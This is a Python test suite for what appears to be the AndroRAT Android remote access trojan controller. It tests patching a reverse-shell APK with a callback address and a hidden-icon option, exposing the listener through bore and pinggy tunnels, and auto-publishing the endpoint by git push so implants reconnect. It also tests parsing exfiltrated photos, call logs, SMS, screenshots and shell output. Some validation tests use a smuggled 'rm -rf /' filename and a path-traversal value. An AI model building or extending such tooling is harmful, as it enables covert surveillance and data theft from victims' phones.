import os
import re
import socket
import sys
import threading
import time

import pytest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import utils
from utils import (Session, SessionLost, accept_session, is_safe_filename,
                   is_valid_host, is_valid_ip, is_valid_port,
                   patch_config_smali, split_getfile_payload,
                   split_putfile_command, extract_clinit_block,
                   validate_patched_config)
from tunnel import parse_bore_line, parse_pinggy_line, TunnelError, start_tunnel


# ---------------------------------------------------------------------------
# validation
# ---------------------------------------------------------------------------

def test_is_valid_ip():
    assert is_valid_ip("192.168.0.1")
    assert is_valid_ip("0.0.0.0")
    assert not is_valid_ip("256.1.1.1")
    assert not is_valid_ip("1.2.3")
    assert not is_valid_ip("bore.pub")
    assert not is_valid_ip("")


def test_is_valid_host():
    assert is_valid_host("bore.pub")
    assert is_valid_host("abc-123.free.pinggy.online")
    assert is_valid_host("10.0.0.1")
    assert not is_valid_host("-bad.example")
    assert not is_valid_host("has spaces")
    assert not is_valid_host("")
    assert not is_valid_host("a" * 300)


def test_is_valid_port():
    assert is_valid_port("1")
    assert is_valid_port("65535")
    assert is_valid_port(8080)
    assert not is_valid_port("0")
    assert not is_valid_port("65536")
    assert not is_valid_port("http")
    assert not is_valid_port(None)


def test_is_safe_filename():
    assert is_safe_filename("karma.apk")
    assert is_safe_filename("my-app_v1.apk")
    assert not is_safe_filename("evil.apk; rm -rf /")
    assert not is_safe_filename("../escape.apk")
    assert not is_safe_filename("a b.apk")
    assert not is_safe_filename("")


# ---------------------------------------------------------------------------
# config.smali patching
# ---------------------------------------------------------------------------

SAMPLE_SMALI = """
.class public Lcom/example/reverseshell2/config;
.super Ljava/lang/Object;
.source "config.java"

# static fields
.field public static IP:Ljava/lang/String;

.field public static icon:Z

.field public static port:Ljava/lang/String;

# direct methods
.method static constructor <clinit>()V
    .locals 1

    .line 4
    const-string v0, "127.0.0.1"

    sput-object v0, Lcom/example/reverseshell2/config;->IP:Ljava/lang/String;

    .line 5
    const-string v0, "8080"

    sput-object v0, Lcom/example/reverseshell2/config;->port:Ljava/lang/String;

    .line 6
    const/4 v0, 0x1

    sput-boolean v0, Lcom/example/reverseshell2/config;->icon:Z

    return-void
.end method
"""


def test_patch_config_smali_roundtrip():
    patched = patch_config_smali(SAMPLE_SMALI, "1.2.3.4", "4444", True)
    assert 'const-string v0, "1.2.3.4"' in patched
    assert 'const-string v0, "4444"' in patched
    assert "const/4 v0, 0x0" in patched  # visible icon
    patched = patch_config_smali(SAMPLE_SMALI, "x.y.z.free.pinggy.online", "37315", False)
    assert 'const-string v0, "x.y.z.free.pinggy.online"' in patched
    assert 'const-string v0, "37315"' in patched
    assert "const/4 v0, 0x1" in patched  # hidden icon


def test_patch_config_smali_rejects_unknown_layout():
    broken = SAMPLE_SMALI.replace('const-string v0, "8080"', "const-string v1, \"8080\"")
    with pytest.raises(ValueError):
        patch_config_smali(broken, "1.2.3.4", "4444", True)
    with pytest.raises(ValueError):
        patch_config_smali("no clinit at all", "1.2.3.4", "4444", True)


def test_validate_patched_config_catches_drift():
    patched = patch_config_smali(SAMPLE_SMALI, "1.2.3.4", "4444", True)
    with pytest.raises(ValueError):
        validate_patched_config(patched, "9.9.9.9", "4444", "0x0")
    with pytest.raises(ValueError):
        validate_patched_config(patched, "1.2.3.4", "4444", "0x1")


def test_real_config_smali_is_patchable():
    path = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                        "Compiled_apk", "smali", "com", "example", "reverseshell2", "config.smali")
    if not os.path.exists(path):
        pytest.skip("smali snapshot not present")
    with open(path) as fh:
        text = fh.read()
    patched = patch_config_smali(text, "192.168.1.7", "5555", False)
    assert 'const-string v0, "192.168.1.7"' in patched
    assert 'const-string v0, "5555"' in patched


# ---------------------------------------------------------------------------
# file-transfer parsing
# ---------------------------------------------------------------------------

def test_split_getfile_payload():
    assert split_getfile_payload("report|_|pdf|_|QUJD") == ("report", "pdf", "QUJD")
    assert split_getfile_payload("noext|_|bin|_|QQ==") == ("noext", "bin", "QQ==")
    # names without a dot arrive with a made-up ext field on the wire
    assert split_getfile_payload("plain|_|bin|_|QQ==") == ("plain", "bin", "QQ==")
    # stray sentinel and whitespace are stripped
    assert split_getfile_payload("a|_|b|_|Y2F0END123\n") == ("a", "b", "Y2F0")
    assert split_getfile_payload("a|_|b") is None
    assert split_getfile_payload("") is None
    assert split_getfile_payload("a|_|b|_|c|_|d") is None
    # path traversal in the name collapses to a basename
    assert split_getfile_payload("../../etc/passwd|_|txt|_|YQ==") == ("passwd", "txt", "YQ==")


def test_split_putfile_command():
    assert split_putfile_command("/sdcard/x/photo.jpg") == ("photo", "jpg")
    # multi-dot names round-trip intact: stem keeps inner dots
    assert split_putfile_command("archive.tar.gz") == ("archive.tar", "gz")
    assert split_putfile_command("noext") == ("noext", "bin")
    assert split_putfile_command("weird.$name") == ("weird", "name")
    assert split_putfile_command(".hidden") == ("hidden", "bin")
    assert split_putfile_command("") is None


# ---------------------------------------------------------------------------
# session: v2 framing
# ---------------------------------------------------------------------------

def _pair():
    a, b = socket.socketpair()
    return a, b


def test_v2_frame_roundtrip():
    a, b = _pair()
    s = Session(a, Session.MODE_V2)
    s.send_command("takepic 0")
    peer = Session(b, Session.MODE_V2)
    assert peer.read_message(first_timeout=2) == "takepic 0"
    a.close(); b.close()


def test_v2_frames_survive_split_and_merge():
    a, b = _pair()
    peer = Session(b, Session.MODE_V2)
    payload = "x" * 5000
    frame = ("%d\n" % len(payload.encode())).encode() + payload.encode()
    # byte-at-a-time delivery, two frames back to back
    def writer():
        for byte in frame + frame:
            a.sendall(bytes([byte]))
            time.sleep(0.0002)
    t = threading.Thread(target=writer)
    t.start()
    assert peer.read_message(first_timeout=10) == payload
    assert peer.read_message(first_timeout=10) == payload
    t.join()
    a.close(); b.close()


def test_v2_disconnect_raises():
    a, b = _pair()
    peer = Session(b, Session.MODE_V2)
    a.close()
    with pytest.raises(SessionLost):
        peer.read_message(first_timeout=2)


def test_v2_corrupt_header_raises():
    a, b = _pair()
    peer = Session(b, Session.MODE_V2)
    a.sendall(b"not-a-length\n")
    with pytest.raises(SessionLost):
        peer.read_message(first_timeout=2)
    a.close(); b.close()


def test_v2_frame_too_large_raises():
    a, b = _pair()
    peer = Session(b, Session.MODE_V2)
    a.sendall(b"99999999999\n")
    with pytest.raises(SessionLost):
        peer.read_message(first_timeout=2)
    a.close(); b.close()


# ---------------------------------------------------------------------------
# session: legacy hardening
# ---------------------------------------------------------------------------

def test_legacy_marker_and_payload_split_across_reads():
    a, b = _pair()
    s = Session(b, Session.MODE_LEGACY)
    # marker in one write, payload chunked so that END123 itself is split
    a.sendall(b"IMAGE\nQUJD")
    time.sleep(0.05)
    a.sendall(b"REV")
    time.sleep(0.05)
    a.sendall(b"END1")
    time.sleep(0.05)
    a.sendall(b"23\n")
    msg = s.read_message(first_timeout=2, idle_timeout=0.2)
    assert msg == "IMAGE"
    assert s.read_payload(timeout=2) == "QUJDREV"
    a.close(); b.close()


def test_legacy_merged_marker_payload_and_next_message():
    a, b = _pair()
    s = Session(b, Session.MODE_LEGACY)
    a.sendall(b"callLogs\nlog data here\nEND123\nNEXT REPLY\n")
    assert s.read_message(first_timeout=2, idle_timeout=0.2) == "callLogs"
    assert s.read_payload(timeout=2) == "log data here\n"
    assert s.read_message(first_timeout=2, idle_timeout=0.2).strip() == "NEXT REPLY"
    a.close(); b.close()


def test_legacy_plain_reply_coalesces_across_writes():
    a, b = _pair()
    s = Session(b, Session.MODE_LEGACY)
    def writer():
        a.sendall(b"deviceInfo par")
        time.sleep(0.05)
        a.sendall(b"t two\n")
    t = threading.Thread(target=writer)
    t.start()
    msg = s.read_message(first_timeout=2, idle_timeout=0.3)
    t.join()
    assert msg == "deviceInfo part two\n"
    a.close(); b.close()


def test_legacy_disconnect_raises_instead_of_busy_looping():
    a, b = _pair()
    s = Session(b, Session.MODE_LEGACY)
    a.sendall(b"IMAGE\nhalf a pay")
    a.close()
    with pytest.raises(SessionLost):
        s.read_payload(timeout=2)


def test_legacy_shell_chunk_idle_returns_none():
    a, b = _pair()
    s = Session(b, Session.MODE_LEGACY)
    assert s.read_shell_chunk(timeout=0.2) is None
    a.sendall(b"chunk one\nEND123\nchunk two\nEND123\n")
    assert s.read_shell_chunk(timeout=1) == "chunk one\n"
    assert s.read_shell_chunk(timeout=1) == "chunk two\n"
    assert s.read_shell_chunk(timeout=0.2) is None
    a.close(); b.close()


def test_accept_session_detects_v2_and_legacy():
    def handshake(first_write):
        server = socket.socket()
        server.bind(("127.0.0.1", 0))
        server.listen(1)
        port = server.getsockname()[1]
        client = socket.create_connection(("127.0.0.1", port))
        client.sendall(first_write)
        results = []
        t = threading.Thread(target=lambda: results.append(accept_session(server)))
        t.start()
        t.join(timeout=5)
        server.close()
        session, addr, model = results[0]
        return session, client

    session, client = handshake(b"ANDRORAT2 Pixel 7\n")
    assert session.mode == Session.MODE_V2
    client.close()
    session.sock.close()

    session, client = handshake(b"Hello there, welcome to reverse shell of Old Phone\n")
    assert session.mode == Session.MODE_LEGACY
    assert session.read_message(first_timeout=2, idle_timeout=0.2).startswith("Hello there")
    client.close()
    session.sock.close()


# ---------------------------------------------------------------------------
# tunnel output parsing
# ---------------------------------------------------------------------------

def test_find_binary_falls_back_to_working_dir(tmp_path, monkeypatch):
    from tunnel import _find_binary
    monkeypatch.chdir(tmp_path)
    fake = tmp_path / "bore.exe"
    fake.write_text("")
    monkeypatch.setattr("shutil.which", lambda name: None)
    assert _find_binary("bore") == str(fake)
    assert _find_binary("definitely-missing") is None


def test_find_java_uses_java_home(tmp_path, monkeypatch):
    from utils import _find_java
    monkeypatch.setattr("shutil.which", lambda name: None)
    monkeypatch.setenv("JAVA_HOME", str(tmp_path))
    exe = "java.exe" if os.name == "nt" else "java"
    bindir = tmp_path / "bin"
    bindir.mkdir()
    fake = bindir / exe
    fake.write_text("")
    assert _find_java() == str(fake)
    monkeypatch.delenv("JAVA_HOME")
    monkeypatch.setattr("glob.glob", lambda pattern: [])
    monkeypatch.setattr("os.path.isfile", lambda p: False)
    assert _find_java() is None


def test_start_parse_survives_bad_utf8_and_ansi():
    from tunnel import _start_and_parse
    import re as _re
    # byte-level construction: zero escape sequences to get mangled
    prog = ("import sys; w = sys.stdout.buffer; "
            "w.write(bytes([255, 254]) + b' fancy banner' + bytes([10])); "
            "w.write(bytes([27]) + b'[1mtcp://x.y.free.pinggy.online:' + bytes([27]) + b'[0m' "
            "+ bytes([27]) + b'[32m37315' + bytes([27]) + b'[0m' + bytes([10])); w.flush()")

    def parse(line):
        m = _re.search(r"tcp://([A-Za-z0-9.-]+):(\d+)", line)
        return m.groups() if m else None

    got = _start_and_parse([sys.executable, "-c", prog], parse, "pinggy", timeout=10)
    assert got.host == "x.y.free.pinggy.online"
    assert got.port == 37315


def test_pinggy_command_token_and_anonymous():
    from tunnel import _pinggy_command
    anon = _pinggy_command(8000)
    assert anon[-1] == "tcp@free.pinggy.io"
    assert "0:localhost:8000" in anon
    tok = _pinggy_command(8000, token="SEKRIT")
    assert tok[-1] == "SEKRIT+tcp@free.pinggy.io"
    assert "PreferredAuthentications=password,keyboard-interactive" in tok


def test_start_parse_reports_password_prompt():
    from tunnel import _start_and_parse, TunnelError
    seen = []
    cmd = [sys.executable, "-c",
           "print('tcp@free.pinggy.io\\'s password: ', end='', flush=True); "
           "import time; time.sleep(0.3); print('Permission denied')"]
    with pytest.raises(TunnelError) as err:
        _start_and_parse(cmd, lambda line: None, "pinggy", timeout=6,
                         on_prompt=lambda: seen.append(True))
    assert seen == [True]
    assert "type any password" in str(err.value)


def test_tunnel_connect_failure_hint():
    from tunnel import _start_and_parse, TunnelError
    cmd = [sys.executable, "-c",
           "print('Error: could not connect to bore.pub:7835'); print('Caused by: timed out')"]
    with pytest.raises(TunnelError) as err:
        _start_and_parse(cmd, lambda line: None, "bore", timeout=5)
    assert "pinggy" in str(err.value)
    assert "blocking" in str(err.value)


def test_parse_bore_line():
    assert parse_bore_line("listening at bore.pub:41235\n") == ("bore.pub", "41235")
    assert parse_bore_line("2025-01-01 INFO starting") is None


def test_parse_pinggy_line():
    line = "visit: tcp://rndnj-103-170-183-11.a.free.pinggy.online:37315\n"
    assert parse_pinggy_line(line) == ("rndnj-103-170-183-11.a.free.pinggy.online", "37315")
    assert parse_pinggy_line("https://abc.free.pinggy.online") is None


def test_start_tunnel_unknown_provider():
    with pytest.raises(TunnelError):
        start_tunnel("ngrok", 8000)


# ---------------------------------------------------------------------------
# endpoint publishing (tunnel_config.txt remote config)
# ---------------------------------------------------------------------------

def test_write_endpoint_file(tmp_path):
    from utils import write_endpoint_file
    p = tmp_path / "tunnel_config.txt"
    write_endpoint_file("bore.pub", "21000", str(p))
    text = p.read_text()
    assert text.strip().splitlines()[-1] == "bore.pub:21000"
    assert text.splitlines()[0].startswith("#")


def test_publish_endpoint_success(tmp_path, monkeypatch):
    from utils import publish_endpoint
    calls = []

    class R:
        returncode = 0
        stdout = b""
        stderr = b""

    def fake_run(cmd, capture_output=True):
        calls.append(list(cmd))
        return R()

    monkeypatch.setattr("subprocess.run", fake_run)
    ok, msg = publish_endpoint("x.example", "1234", str(tmp_path / "tunnel_config.txt"))
    assert ok and "reconnect" in msg
    assert calls[0][:2] == ["git", "add"]
    assert calls[-1][:2] == ["git", "push"]
    assert (tmp_path / "tunnel_config.txt").read_text().splitlines()[-1] == "x.example:1234"


def test_publish_endpoint_unchanged(tmp_path, monkeypatch):
    from utils import publish_endpoint

    class R:
        returncode = 1
        stdout = b"nothing to commit, working tree clean\n"
        stderr = b""

    class OK:
        returncode = 0
        stdout = b""
        stderr = b""

    def fake_run(cmd, capture_output=True):
        return OK() if cmd[1] == "add" else R()

    monkeypatch.setattr("subprocess.run", fake_run)
    ok, msg = publish_endpoint("x", "1", str(tmp_path / "tunnel_config.txt"))
    assert ok and "already published" in msg


def test_publish_endpoint_push_failure(tmp_path, monkeypatch):
    from utils import publish_endpoint

    def fake_run(cmd, capture_output=True):
        class R:
            returncode = 1
            stdout = b""
            stderr = b"error: failed to push some refs\n"

        class OK:
            returncode = 0
            stdout = b""
            stderr = b""

        return R() if cmd[1] == "push" else OK()

    monkeypatch.setattr("subprocess.run", fake_run)
    ok, msg = publish_endpoint("x", "1", str(tmp_path / "tunnel_config.txt"))
    assert not ok and "manually" in msg


def test_publish_flag_in_parser():
    from androRAT import parse_args
    assert parse_args(["--shell", "--tunnel", "pinggy", "--publish"]).publish
    assert not parse_args(["--shell"]).publish


def test_shell_tunnel_mode_parses():
    from androRAT import parse_args
    a = parse_args(["--shell", "--tunnel", "bore", "--tunnel-port", "21000", "--publish"])
    assert a.shell and a.tunnel == "bore" and a.tunnel_port == "21000"


# ---------------------------------------------------------------------------
# screenshot + sms boxes: dead-code revival (CHANGE round 2026-12-03)
# ---------------------------------------------------------------------------

def test_screenshot_marker_is_a_payload_marker():
    # merged marker+payload streams must peel correctly for screenshot
    assert "screenshot" in Session._LEGACY_PAYLOAD_MARKERS


def test_legacy_screenshot_merged_marker_payload():
    a, b = _pair()
    s = Session(b, Session.MODE_LEGACY)
    a.sendall(b"screenshot\nUE5HREFUQQ==\nEND123\n")
    assert s.read_message(first_timeout=2, idle_timeout=0.2) == "screenshot"
    assert s.read_payload(timeout=2) == "UE5HREFUQQ==\n"
    a.close(); b.close()


def test_readsms_box_names_are_sanitized(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    import utils as U

    class FakeClient:
        def read_payload(self):
            return "body text"

    saved = []
    real_open = open

    (tmp_path / "Dumps").mkdir()
    U.readSMS(FakeClient(), "../../evil/box")
    dumps = list(tmp_path.rglob("*.txt"))
    assert len(dumps) == 1
    # no path traversal: the file lands directly under Dumps/, named evilbox_*.txt
    assert dumps[0].parent.name == "Dumps"
    assert dumps[0].name.startswith("evilbox_")
